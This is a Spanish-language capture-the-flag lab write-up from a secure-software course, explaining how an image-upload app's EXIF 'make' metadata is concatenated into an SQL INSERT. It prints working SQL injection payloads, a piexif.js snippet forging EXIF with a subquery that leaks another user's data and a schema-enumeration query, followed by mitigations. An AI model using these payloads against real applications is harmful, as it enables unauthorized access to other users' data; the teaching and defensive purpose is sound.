![Origen](https://img.shields.io/badge/Origen-Curso%20Empresa-blueviolet)
![Plataforma](https://img.shields.io/badge/Plataforma-softwareseguro.com.ar-informational)
![Módulo](https://img.shields.io/badge/M%C3%B3dulo-IX%20SQLi-blue)
![Objetivo](https://img.shields.io/badge/Objetivo-Lab%20Mis%20viajes-green)
![Categoría](https://img.shields.io/badge/Vulnerabilidad-SQLi%20via%20EXIF%20metadata-critical)

# 🧳 Laboratorio "Mis viajes" — SQLi vía metadato EXIF (`make`)

> ℹ️ **Nota:** Entrega del **Módulo IX (SQL Injection)** del curso de ciberseguridad pagado por la empresa en la plataforma [softwareseguro.com.ar](https://courses.softwareseguro.com.ar). Challenge-id `27`. Estado: **Resuelto / Completado**.

---

## 🧠 Enunciado

> Una app de fotos de viajes permite **subir imágenes** con una descripción. Hay datos de **otros usuarios** que no deberías poder ver. Conseguí la flag.

---

## 🔍 Análisis — dónde está (y dónde NO) la inyección

La subida es un `POST /upload` con JSON (**sin autenticación**):

```json
{ "image": "<dataURL base64>", "description": "...", "user_id": <n> }
```

El servidor procesa la imagen y guarda metadatos. Probando cada campo:

| Campo | ¿Inyectable? | Por qué |
|---|---|---|
| `description` | ❌ | Va **parametrizada** (segura). |
| Ruta `/images/<uuid>` | ❌ | `<uuid>` está **validado**. |
| **EXIF `make`** (fabricante) | ✅ | Se extrae de la imagen y se mete en el `INSERT` con **f-string / concatenación**. |

👉 El vector real es el **metadato EXIF `make`** de la imagen subida: el backend hace algo como:

```sql
INSERT INTO imagenes (..., make) VALUES (..., '<EXIF.make>')
```

Y luego `GET /images/<USER_ID>` muestra el campo `make`. Como el `make` se concatena, se inyecta ahí.

---

## 💥 Explotación

No se puede inyectar EXIF con una imagen generada por `canvas.toDataURL('image/jpeg')` (sale un JPEG mínimo **sin** EXIF → `make` nulo). Se forja el EXIF con **piexif.js** (CDN) y se usa **concatenación SQLite** (`||`) en el valor de `make`:

```js
// piexif desde CDN
const exif = piexif.dump({
  "0th": { [piexif.ImageIFD.Make]: "'||(SELECT description FROM imagenes WHERE user_id=<OTRO> LIMIT 1)||'" }
});
const withExif = piexif.insert(exif, baseJpegDataURL);  // baseJpegDataURL = canvas JPEG
// POST /upload { image: withExif, description:"x", user_id: <MI_ID> }
```

El `make` almacenado queda siendo el **resultado de la subconsulta** (la `description` secreta de otro usuario). Luego se lee en:

```http
GET /images/<MI_USER_ID>
```

y el campo **"Fabricante / make"** muestra el dato filtrado = **flag**.

> `USER_ID` es una variable global de la página (se usa **inline**, sin imprimirla).
> Enumeración del esquema con el mismo vector: `'||(SELECT group_concat(name) FROM pragma_table_info('imagenes'))||'`.

---

## ✅ Resultado

| Dato | Valor |
|---|---|
| Vector | **SQLi vía EXIF `make`** en `POST /upload` (concatenado en el INSERT) |
| Técnica | Forjar EXIF con **piexif.js** + concat SQLite `||` |
| Lectura | `GET /images/<user_id>` muestra `make` |
| Dónde está el flag | `description` de una imagen de **otro usuario** |
| **Flag** | `‹32 hex — capturado en el solve; lab marcado Completado en la plataforma›` |

Juez: **válido** → laboratorio **Resuelto**. ✅

---

## 🔓 Vulnerabilidades

1. **SQL Injection** por concatenar un **metadato EXIF** (`make`) controlable por el atacante (CWE-89).
2. **Confianza en metadatos de archivo**: el EXIF de una imagen subida es input no confiable, igual que un campo de formulario.
3. **Falla de autorización horizontal**: se leen descripciones de otros `user_id`.

## 🛡️ Mitigación (.NET / buenas prácticas)

- **Parametrizar** el INSERT que guarda metadatos EXIF (nunca f-string/concatenación):
  ```csharp
  cmd.CommandText = "INSERT INTO Imagenes (..., Make) VALUES (..., @make)";
  cmd.Parameters.Add("@make", SqlDbType.NVarChar).Value = exifMake;
  ```
- **Sanitizar/normalizar EXIF** al subir (o descartarlo si no se usa).
- **Autorización a nivel de recurso**: `/images/<id>` solo debe devolver imágenes del usuario dueño (ownership check server-side) → ver Módulo II (IDOR).
- **Mínimo privilegio** del usuario de BD.
